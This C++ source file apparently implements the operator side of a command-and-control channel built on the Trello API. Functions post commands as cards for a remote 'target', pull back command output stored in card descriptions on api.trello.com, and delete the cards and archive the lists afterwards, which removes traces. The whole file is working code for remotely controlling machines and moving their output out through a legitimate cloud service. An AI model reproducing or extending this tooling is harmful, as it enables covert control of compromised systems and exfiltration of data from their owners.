#include "trello_api.h"
#include "../config.h"
#include "http_utils.h"

#include <windows.h>
#include <cctype>
#include <iostream>
#include <iomanip>
#include <sstream>
#include <vector>

std::string UrlEncode(const std::string& value) {
    std::ostringstream escaped;
    escaped.fill('0');
    escaped << std::hex;
    for (char c : value) {
        if (isalnum((unsigned char)c) || c == '-' || c == '_' || c == '.' || c == '~') {
            escaped << c;
        } else if (c == ' ') {
            escaped << '+';
        } else {
            escaped << '%' << std::uppercase << std::setw(2) << int((unsigned char)c);
        }
    }
    return escaped.str();
}

std::wstring BuildPath(const std::string& endpoint) {
    std::string full = endpoint;
    if (full.find('?') != std::string::npos)
        full += "&key=" + API_KEY + "&token=" + TOKEN;
    else
        full += "?key=" + API_KEY + "&token=" + TOKEN;
    return std::wstring(full.begin(), full.end());
}

std::string TruncateCardName(const std::string& name) {
    return name.substr(0, name.size() > 50 ? 50 : name.size());
}

std::string CreateTrelloList(const std::string& boardId, const std::string& listName) {
    std::string escapedName = JsonEscape(listName);
    std::cout << "[*] Creating Trello list: " << escapedName << std::endl;
    std::string jsonBody = "{\"name\":\"" + escapedName + "\",\"idBoard\":\"" + boardId + "\"}";
    std::string urlPath = "/1/lists?key=" + API_KEY + "&token=" + TOKEN;
    std::cout << "[*] POSTing to: " << urlPath << std::endl;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());
    std::string resp = HttpPost(L"api.trello.com", wUrlPath.c_str(), jsonBody);
    std::cout << "[*] Response: " << resp << std::endl;
    return JsonExtractString(resp, "id");
}

static std::string TruncateForTrelloDesc(const std::string& result) {
    if (result.size() <= TRELLO_DESC_MAX)
        return result;

    const std::string markerPrefix = "\n\n[truncated: output was ";
    const std::string markerSuffix = " chars; showing first ";
    const std::string markerEnd = "]";

    const size_t approxMarkerLen =
        markerPrefix.size() + 20 + markerSuffix.size() + 20 + markerEnd.size();
    size_t keep = (TRELLO_DESC_MAX > approxMarkerLen)
        ? (TRELLO_DESC_MAX - approxMarkerLen)
        : TRELLO_DESC_MAX;

    std::string truncated = result.substr(0, keep);
    truncated += markerPrefix + std::to_string(result.size())
              + markerSuffix + std::to_string(keep) + markerEnd;
    return truncated;
}

std::string PostResults(const std::string& command, const std::string& result, const std::string& listId) {
    std::string safeResult = TruncateForTrelloDesc(result);

    std::string jsonBody =
        "{\"idList\":\"" + JsonEscape(listId) +
        "\",\"name\":\"" + JsonEscape(TruncateCardName(command)) +
        "\",\"desc\":\"" + JsonEscape(safeResult) + "\"}";

    std::string urlPath = "/1/cards?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());
    return HttpPost(L"api.trello.com", wUrlPath.c_str(), jsonBody);
}

std::string PostCommandToTarget(const std::string& cmdListId, const std::string& command) {
    std::string fullQuery = "?key=" + API_KEY + "&token=" + TOKEN +
                            "&idList=" + cmdListId +
                            "&name=" + UrlEncode(command);
    std::wstring wPath = std::wstring(L"/1/cards") + std::wstring(fullQuery.begin(), fullQuery.end());
    std::string resp = HttpPost(L"api.trello.com", wPath.c_str(), "");
    std::cout << "[+] Command posted.\n";
    return JsonExtractString(resp, "id");
}

void DeleteCommandCard(const std::string& cardId) {
    std::string deletePath = "/1/cards/" + cardId;
    std::wstring wDeletePath = BuildPath(deletePath);
    HttpDelete(L"api.trello.com", wDeletePath.c_str());
}

bool FetchSingleResultForTarget(const std::string& resListId, std::string& command, std::string& output) {
    std::string listPath = "/1/lists/" + resListId + "/cards?filter=open";
    std::wstring wListPath = BuildPath(listPath);
    std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
    if (cardsJson.empty()) return false;

    std::vector<std::string> cardIds   = JsonExtractArrayStrings(cardsJson, "id");
    std::vector<std::string> cardNames = JsonExtractArrayStrings(cardsJson, "name");
    std::vector<std::string> cardDescs = JsonExtractArrayStrings(cardsJson, "desc");

    if (cardIds.empty()) return false;

    size_t count = cardIds.size();
    if (cardNames.size() < count) count = cardNames.size();
    if (cardDescs.size() < count) count = cardDescs.size();

    for (size_t i = 0; i < count; ++i) {
        std::string desc = UnescapeJson(cardDescs[i]);
        if (desc.rfind("TRELLO_FILE_MANIFEST:", 0) == 0 ||
            desc.rfind("https://", 0) == 0 ||
            desc.rfind("http://", 0) == 0) {
            continue;
        }

        command = UnescapeJson(cardNames[i]);
        output  = desc;

        std::string deletePath = "/1/cards/" + cardIds[i];
        std::wstring wDeletePath = BuildPath(deletePath);
        HttpDelete(L"api.trello.com", wDeletePath.c_str());
        return true;
    }

    return false;
}

bool FetchAllResultsForTarget(const std::string& resListId) {
    std::string cmd, out;
    bool found = false;
    while (FetchSingleResultForTarget(resListId, cmd, out)) {
        std::cout << out;
        if (!out.empty() && out.back() != '\n')
            std::cout << std::endl;
        found = true;
    }
    return found;
}

void DeleteAllCardsInList(const std::string& listId) {
    std::string listPath = "/1/lists/" + listId + "/cards?filter=open";
    std::wstring wListPath = BuildPath(listPath);
    std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
    for (const auto& cardId : JsonExtractArrayStrings(cardsJson, "id")) {
        std::string deletePath = "/1/cards/" + cardId;
        HttpDelete(L"api.trello.com", BuildPath(deletePath).c_str());
    }
}

bool ArchiveList(const std::string& listId) {
    std::string putPath = "/1/lists/" + listId + "?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wPutPath(putPath.begin(), putPath.end());
    std::string resp = HttpPut(L"api.trello.com", wPutPath.c_str(), "{\"closed\":true}");
    return !resp.empty();
}

void DeleteCardByNameInList(const std::string& listId, const std::string& cardName) {
    std::string listPath = "/1/lists/" + listId + "/cards?filter=open";
    std::wstring wListPath = BuildPath(listPath);
    std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
    auto ids   = JsonExtractArrayStrings(cardsJson, "id");
    auto names = JsonExtractArrayStrings(cardsJson, "name");
    for (size_t i = 0; i < names.size(); ++i) {
        if (names[i] == cardName) {
            HttpDelete(L"api.trello.com", BuildPath("/1/cards/" + ids[i]).c_str());
            break;
        }
    }
}

std::string CreateTrelloCard(const std::string& listId, const std::string& cardName) {
    std::string escapedName = JsonEscape(TruncateCardName(cardName));
    std::string jsonBody = "{\"name\":\"" + escapedName + "\",\"idList\":\"" + listId + "\"}";
    std::string urlPath = "/1/cards?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());
    std::string resp = HttpPost(L"api.trello.com", wUrlPath.c_str(), jsonBody);
    return JsonExtractString(resp, "id");
}

bool UpdateCardDesc(const std::string& cardId, const std::string& description) {
    std::string jsonBody = "{\"desc\":\"" + JsonEscape(description) + "\"}";
    std::string urlPath = "/1/cards/" + cardId + "?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());
    std::string resp = HttpPut(L"api.trello.com", wUrlPath.c_str(), jsonBody);
    return !resp.empty();
}
